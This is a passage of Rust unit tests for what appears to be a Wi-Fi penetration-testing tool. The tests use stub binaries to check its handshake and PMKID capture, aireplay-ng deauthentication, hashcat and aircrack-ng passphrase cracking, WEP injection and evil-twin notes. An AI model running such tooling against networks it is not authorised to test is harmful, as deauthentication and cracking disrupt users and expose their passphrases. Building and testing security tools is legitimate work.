        let dir = std::env::temp_dir().join(format!("shabaka-{name}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        dir
    }

    const CSV: &str = "BSSID, First time seen, Last time seen, channel, Speed, Privacy, Cipher, Authentication, Power, # beacons, # IV, LAN IP, ID-length, ESSID, Key\n5C:A6:E6:1B:22:0A, 2026-12-14 14:00:00, 2026-12-14 14:05:00, 11, 130, WPA2, CCMP TKIP, PSK, -48, 120, 0, 0.0.0.0, 4, test, \n\nStation MAC, First time seen, Last time seen, Power, # packets, BSSID, Probed ESSIDs\nF0:18:98:11:22:33, 2026-12-14 14:01:00, 2026-12-14 14:05:00, -52, 41, 5C:A6:E6:1B:22:0A, \n";

    #[test]
    fn the_capture_stage_finds_a_handshake_in_a_capture_that_holds_one() {
        let dir = work_dir("capture-stub");
        let stub = stub(&dir, &crate::capture::fixtures::handshake_pcap(), CSV);
        let session = dir.join("session");
        std::fs::create_dir_all(&session).unwrap();
        let mut real = Real::new();
        real.set_airodump(&stub);
        // lo exists on every Linux box; the stub ignores which interface it was given
        real.start_capture("lo", BSSID, 11, &session).expect("the capture must start");
        // the stub writes the file at once; the poll is on a two second clock,
        // so give it that and one more turn
        let mut frames = 0;
        let mut handshakes = 0;
        for _ in 0..3 {
            std::thread::sleep(Duration::from_millis(1100));
            let (f, h) = real.poll_capture();
            frames = f;
            handshakes = h;
            if handshakes > 0 {
                break;
            }
        }
        real.stop_capture();
        assert!(frames >= 5, "the capture file holds five frames, the stage saw {frames}");
        assert_eq!(handshakes, 1, "the file holds a complete four-way handshake");
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn frames_on_the_channel_are_recorded_even_when_they_are_not_the_target() {
        let dir = work_dir("capture-other-bssid");
        let other = crate::capture::fixtures::pcap_with(vec![
            crate::capture::fixtures::beacon(false),
            crate::capture::fixtures::eapol(1),
        ]);
        let stub = stub(&dir, &other, CSV);
        let session = dir.join("session");
        std::fs::create_dir_all(&session).unwrap();
        let mut real = Real::new();
        real.set_airodump(&stub);
        // a capture that is told to look for a different network than the one
        // in the file must still report the frames it recorded
        real.start_capture("lo", "00:11:22:33:44:55", 11, &session).unwrap();
        std::thread::sleep(Duration::from_millis(1100));
        let (frames, handshakes) = real.poll_capture();
        real.stop_capture();
        assert!(frames >= 2, "the frames on the channel are real, saw {frames}");
        assert_eq!(handshakes, 0, "but they are not a handshake for this bssid");
        let _ = std::fs::remove_dir_all(&dir);
    }
    #[test]
    fn the_capture_stage_says_zero_frames_for_a_capture_that_holds_none() {
        let dir = work_dir("capture-empty");
        // a pcap header with no records at all: the file exists, the radio
        // heard nothing
        let stub = stub(&dir, &crate::capture::fixtures::pcap_with(vec![]), CSV);
        let session = dir.join("session");
        std::fs::create_dir_all(&session).unwrap();
        let mut real = Real::new();
        real.set_airodump(&stub);
        real.start_capture("lo", BSSID, 11, &session).unwrap();
        std::thread::sleep(Duration::from_millis(1100));
        let (frames, handshakes) = real.poll_capture();
        real.stop_capture();
        assert_eq!(frames, 0);
        assert_eq!(handshakes, 0);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn the_locked_client_pass_sees_the_station_the_scan_reports() {
        let dir = work_dir("locked-stub");
        let stub = stub(&dir, &crate::capture::fixtures::pcap_with(vec![]), CSV);
        let session = dir.join("session");
        std::fs::create_dir_all(&session).unwrap();
        let mut real = Real::new();
        real.set_airodump(&stub);
        real.start_scan_target("lo", 11, BSSID, &session).expect("the locked pass must start");
        std::thread::sleep(Duration::from_millis(200));
        let aps = real.poll_scan();
        let clients = real.clients();
        real.stop_scan();
        assert_eq!(clients.len(), 1, "the station section has one station");
        assert_eq!(clients[0].bssid, BSSID, "and it is on the target");
        assert_eq!(aps.len(), 1);
        assert_eq!(aps[0].clients, 1, "the scan row shows it");
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn a_second_scan_or_capture_in_one_session_gets_its_own_file() {
        // airodump-ng writes -02, -03 when a file with the prefix exists, while
        // every reader here reads -01: a second run used to read the first
        // run's file
        let dir = work_dir("prefix-stub");
        let stub = stub(&dir, &crate::capture::fixtures::pcap_with(vec![]), CSV);
        let session = dir.join("session");
        std::fs::create_dir_all(&session).unwrap();
        let mut real = Real::new();
        real.set_airodump(&stub);
        real.start_scan("lo", None, &session).unwrap();
        let first = real.scan_file().unwrap();
        real.stop_scan();
        real.start_scan("lo", None, &session).unwrap();
        let second = real.scan_file().unwrap();
        real.stop_scan();
        assert_ne!(first, second, "each run gets its own prefix");
        assert!(first.to_string_lossy().contains("scan1-01.csv"), "{first:?}");
        assert!(second.to_string_lossy().contains("scan2-01.csv"), "{second:?}");
        real.start_capture("lo", BSSID, 11, &session).unwrap();
        let cap = real.capture_file().unwrap();
        real.stop_capture();
        assert!(cap.to_string_lossy().contains("handshake"), "{cap:?}");
        assert!(!cap.to_string_lossy().contains("handshake-01"), "the capture prefix carries the run number");
        let _ = std::fs::remove_dir_all(&dir);
    }
}
#[cfg(test)]
mod exit_status_tests {
    //! The tools' own exit status, against stubs. A tool that exits non-zero
    //! did not do the thing, and the job has to say so instead of reporting a
    //! success nobody can act on.

    use super::*;
    use std::io::Write;
    use std::os::unix::fs::PermissionsExt;

    fn stub(name: &str, body: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!("shabaka-exit-{}", std::process::id()));
        let _ = fs::create_dir_all(&dir);
        let path = dir.join(name);
        let mut f = fs::File::create(&path).unwrap();
        f.write_all(body.as_bytes()).unwrap();
        drop(f);
        let mut perms = fs::metadata(&path).unwrap().permissions();
        perms.set_mode(0o755);
        fs::set_permissions(&path, perms).unwrap();
        path
    }

    fn run(mut job: Job) -> Result<String, String> {
        for _ in 0..100 {
            job.poll();
            if let Some(result) = job.result.clone() {
                return result;
            }
            thread::sleep(Duration::from_millis(50));
        }
        panic!("the job never finished");
    }

    #[test]
    fn a_refused_deauth_is_not_reported_as_sent() {
        // aireplay-ng exits 1 without sending when the card is on the wrong
        // channel: that must not read as accepted frames
        let stub_path = stub("aireplay-refuses", "#!/bin/sh\necho 'No such BSSID available.' >&2\nexit 1\n");
        let dir = std::env::temp_dir().join(format!("shabaka-exit-{}", std::process::id()));
        let _ = fs::create_dir_all(&dir);
        let mut real = Real::new();
        real.set_aireplay(&stub_path.display().to_string());
        let job = real.deauth("lo", "5C:A6:E6:1B:22:0A", "test", None, 8);
        let result = run(job);
        let err = result.expect_err("a non-zero exit is a refusal");
        assert!(err.contains("refused"), "{err}");
        assert!(err.contains("no frames were sent"), "{err}");
    }

    #[test]
    fn a_deauth_that_exits_clean_is_reported_as_sent() {
        let stub_path = stub("aireplay-ok", "#!/bin/sh\nexit 0\n");
        let mut real = Real::new();
        real.set_aireplay(&stub_path.display().to_string());
        let job = real.deauth("lo", "5C:A6:E6:1B:22:0A", "test", None, 8);
        let ok = run(job).expect("exit 0 is a send");
        assert!(ok.contains("sent the frames"), "{ok}");
    }

    #[test]
    fn a_hashcat_run_that_recovers_the_passphrase_says_so_in_the_shape_the_cracker_reads() {
        let stub_path = stub(
            "hashcat-recovers",
            "#!/bin/sh\nfor last; do :; done\nlist=\"$last\"\npot=\"\"\nwhile [ $# -gt 0 ]; do\n  case \"$1\" in\n    --potfile-path) shift; pot=\"$1\";;\n  esac\n  shift\ndone\nprintf 'abc:correct-horse\\n' > \"$pot\"\nexit 0\n",
        );
        let dir = std::env::temp_dir().join(format!("shabaka-hashcat-{}", std::process::id()));
        let _ = fs::create_dir_all(&dir);
        let hash = dir.join("pmkid.22000");
        fs::write(&hash, "WPA*01*aa*bb*cc*dd*ee\n").unwrap();
        let list = dir.join("list.txt");
        fs::write(&list, "password\n").unwrap();
        let mut real = Real::new();
        real.set_hashcat(&stub_path.display().to_string());
        let job = real.crack_hashcat(&hash, &list, &dir);
        let ok = run(job).expect("a potfile entry is a recovery");
        assert!(ok.contains("correct-horse"), "{ok}");
        assert!(job_lines_contain(&ok), "the job's result names the passphrase");
    }

    fn job_lines_contain(text: &str) -> bool {
        text.contains("passphrase recovered")
    }

    #[test]
    fn a_hashcat_run_with_no_potfile_entry_is_a_failure_not_a_silent_success() {
        let stub_path = stub("hashcat-empty", "#!/bin/sh\nexit 1\n");
        let dir = std::env::temp_dir().join(format!("shabaka-hashcat2-{}", std::process::id()));
        let _ = fs::create_dir_all(&dir);
        let hash = dir.join("pmkid.22000");
        fs::write(&hash, "WPA*01*aa*bb*cc*dd*ee\n").unwrap();
        let list = dir.join("list.txt");
        fs::write(&list, "password\n").unwrap();
        let mut real = Real::new();
        real.set_hashcat(&stub_path.display().to_string());
        let err = run(real.crack_hashcat(&hash, &list, &dir)).expect_err("nothing recovered");
        assert!(err.contains("did not recover"), "{err}");
    }

    #[test]
    fn cracking_with_no_capture_file_says_that_rather_than_running_aircrack_on_nothing() {
        let dir = std::env::temp_dir().join(format!("shabaka-nocap-{}", std::process::id()));
        let _ = fs::create_dir_all(&dir);
        let missing = dir.join("handshake9-01.cap");
        let list = dir.join("list.txt");
        fs::write(&list, "password\n").unwrap();
        let real = Real::new();
        let err = run(real.crack(&missing, "5C:A6:E6:1B:22:0A", &list)).expect_err("no file");
        assert!(err.contains("no capture file"), "{err}");
    }
}

#[cfg(test)]
mod pmkid_file_tests {
    //! The PMKID leg reads a file after the tool has run. That file has to be
    //! this run's file: a fixed name means the second run in a session reports
    //! whatever the first one collected.

    use super::*;

    #[test]
    fn a_second_pmkid_run_does_not_get_the_first_runs_file() {
        let folder = Path::new("/tmp/shabaka-pmkid-names");
        let (dump1, hash1) = pmkid_paths(folder, 1);
        let (dump2, hash2) = pmkid_paths(folder, 2);
        assert_ne!(dump1, dump2, "two runs would share one dump file");
        assert_ne!(hash1, hash2, "two runs would share one hash file");
        assert!(
            dump2.to_string_lossy().contains("pmkid2"),
            "the second run's dump is not named for the second run: {}",
            dump2.display()
        );
        assert!(
            hash2.to_string_lossy().contains("pmkid2"),
            "the second run's hash file is not named for the second run: {}",
            hash2.display()
        );
    }

    #[test]
    fn a_stale_file_is_removed_before_the_tool_writes_it() {
        let dir = std::env::temp_dir().join(format!("shabaka-clear-{}", std::process::id()));
        let _ = fs::create_dir_all(&dir);
        let file = dir.join("pmkid1.pcapng");
        fs::write(&file, b"an earlier run").unwrap();
        assert!(file.exists());
        clear(&file);
        assert!(!file.exists(), "a leftover file survived, so the next check would read it");
        let _ = fs::remove_dir_all(&dir);
    }
}

#[cfg(test)]
mod wep_note_tests {
    //! A refused injection is a sentence in a file, not a silence.

    use super::*;

    fn err_file(text: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!("shabaka-wep-{}", std::process::id()));
        let _ = fs::create_dir_all(&dir);
        let path = dir.join(format!("fake-{}.err", text.len()));
        fs::write(&path, text).unwrap();
        path
    }

    #[test]
    fn the_wep_note_names_the_reason_an_injection_child_gave() {
        let err = err_file("wlan0mon is on channel 1, the access point is on 6\n");
        let note = wep_note(&None, false, &[err]);
        assert!(
            note.contains("channel 1"),
            "the injection child's own words are missing from the note: {note:?}"
        );
    }

    #[test]
    fn a_recovered_key_is_still_just_a_recovered_key() {
        let err = err_file("something harmless\n");
        assert_eq!(wep_note(&Some("abc12345".to_string()), true, &[err]), "key recovered");
    }
}

#[cfg(test)]
mod our_mac_tests {
    use super::*;

    #[test]
    fn an_interface_whose_address_cannot_be_read_has_no_mac() {
        assert_eq!(
            our_mac("no-such-radio0"),
            None,
            "a made-up address would go into fake auth and arp replay"
        );
    }
}

#[cfg(test)]
mod log_pair_tests {
    use super::*;
    use std::io::Write;

    #[test]
    fn a_daemons_stdout_and_stderr_do_not_overwrite_each_other() {
        let dir = std::env::temp_dir().join(format!("shabaka-logpair-{}", std::process::id()));
        let _ = fs::create_dir_all(&dir);
        let log = dir.join("hostapd.log");
        let err = dir.join("hostapd.err");
        let (mut out, mut errf) = log_pair(&log, &err).unwrap();
        for i in 0..200 {
            writeln!(out, "stdout line {i} ......................................................").unwrap();
            writeln!(errf, "stderr line {i} ......................................................").unwrap();
        }
        drop(out);
        drop(errf);
        let said = fs::read_to_string(&err).unwrap_or_default();
        assert!(
            said.contains("stderr line 199"),
            "the daemon's stderr did not survive in its own file: {:?}",
            said.chars().take(120).collect::<String>()
        );
        let logged = fs::read_to_string(&log).unwrap_or_default();
        assert!(
            logged.contains("stdout line 199"),
            "the daemon's stdout did not survive: {:?}",
            logged.chars().take(120).collect::<String>()
        );
        let _ = fs::remove_dir_all(&dir);
    }
}

#[cfg(test)]
mod enterprise_note_tests {
    use super::*;

    #[test]
    fn a_twin_that_died_says_why() {
        let dir = std::env::temp_dir().join(format!("shabaka-ent-{}", std::process::id()));
        let _ = fs::create_dir_all(&dir);
        let log = dir.join("hostapd-wpe.log");
        let err = dir.join("hostapd-wpe.err");
        fs::write(&log, "").unwrap();
        fs::write(&err, "Could not set interface wlan0mon flags (UP): Operation not permitted\n").unwrap();
        let mut child = Command::new("sh").args(["-c", "exit 0"]).spawn().unwrap();
        let _ = child.wait();
        let mut engine = Real::new();
        engine.ent = Some(EntProc { child, log, err });
        let status = engine.poll_enterprise();
        assert!(
            status.note.contains("Operation not permitted"),
            "the reason the twin died is not in the note: {:?}",
            status.note
        );
        let _ = fs::remove_dir_all(&dir);
    }
}

#[cfg(test)]
mod potfile_tests {
    use super::*;

    #[test]
    fn a_passphrase_with_a_colon_in_it_survives_the_potfile() {
        let pot = "WPA*01*abcdef0123456789*001122334455*66778899aabb*Ahmed*:pa:ss:word\n";
        assert_eq!(
            passphrase_from_potfile(pot),
            Some("pa:ss:word".to_string()),
            "the passphrase was cut at a colon"
        );
    }

    #[test]
    fn an_empty_potfile_has_no_passphrase() {
        assert_eq!(passphrase_from_potfile(""), None);
        assert_eq!(passphrase_from_potfile("\n\n"), None);
    }
}

#[cfg(test)]
mod deauth_args_tests {
    use super::*;

    #[test]
    fn the_deauth_vector_carries_only_options_the_deauth_attack_takes() {
        let args = deauth_args("5C:A6:E6:1B:22:0A", "Ahmed", Some("F0:18:98:11:22:33"), 8, "wlan0mon");
        assert_eq!(args[0], "--deauth");
        assert!(args.contains(&"-a".to_string()));
        assert!(args.contains(&"-c".to_string()));
        assert!(
            !args.contains(&"-e".to_string()),
            "the deauth attack is given -e, which aireplay-ng documents for fake auth: {args:?}"
        );
        assert_eq!(args.last().unwrap(), "wlan0mon");
    }
}

#[cfg(test)]
mod hcxdumptool_args_tests {
    use super::*;

    #[test]
    fn the_dump_is_asked_for_the_file_and_nothing_else() {
        let args = hcxdumptool_args("wlan0mon", Path::new("/tmp/pmkid1.pcapng"));
        assert_eq!(args[0], "-i");
        assert_eq!(args[1], "wlan0mon");
        assert_eq!(args[2], "-w");
        assert_eq!(args[3], "/tmp/pmkid1.pcapng");
        assert!(
            !args.iter().any(|a| a.starts_with("--enable_status")),
            "the vector still carries a status display flag the tool does not need: {args:?}"
        );
    }
}

#[cfg(test)]
mod export_result_tests {
    use super::*;

    #[test]
    fn a_failed_export_is_not_saved_by_a_leftover_file() {
        let out = Path::new("/tmp/shabaka-handshake.22000");
        let said = export_result(false, true, out);
        assert!(
            said.is_err(),
            "a failed hcxpcapngtool was reported as a written file: {said:?}"
        );
    }

    #[test]
    fn a_good_export_says_where_the_file_is() {
        let out = Path::new("/tmp/shabaka-handshake.22000");
        let said = export_result(true, true, out).unwrap();
        assert!(said.contains("shabaka-handshake.22000"), "{said:?}");
        assert!(export_result(true, false, out).is_err());
    }
}

#[cfg(test)]
mod wep_crack_note_tests {
    use super::*;

    #[test]
    fn a_aircrack_ng_that_exited_badly_is_not_a_search_that_found_nothing() {
        let note = wep_crack_note(false, None, "Segmentation fault", &[]);
        assert!(
            note.contains("aircrack-ng"),
            "the key search did not finish, and the note reads as an answer: {note:?}"
        );
    }

    #[test]
    fn a_finished_search_that_found_nothing_says_so() {
        let note = wep_crack_note(true, None, "Failed to recover the key", &[]);
        assert!(note.contains("no key came out of the capture"), "{note:?}");
    }
}
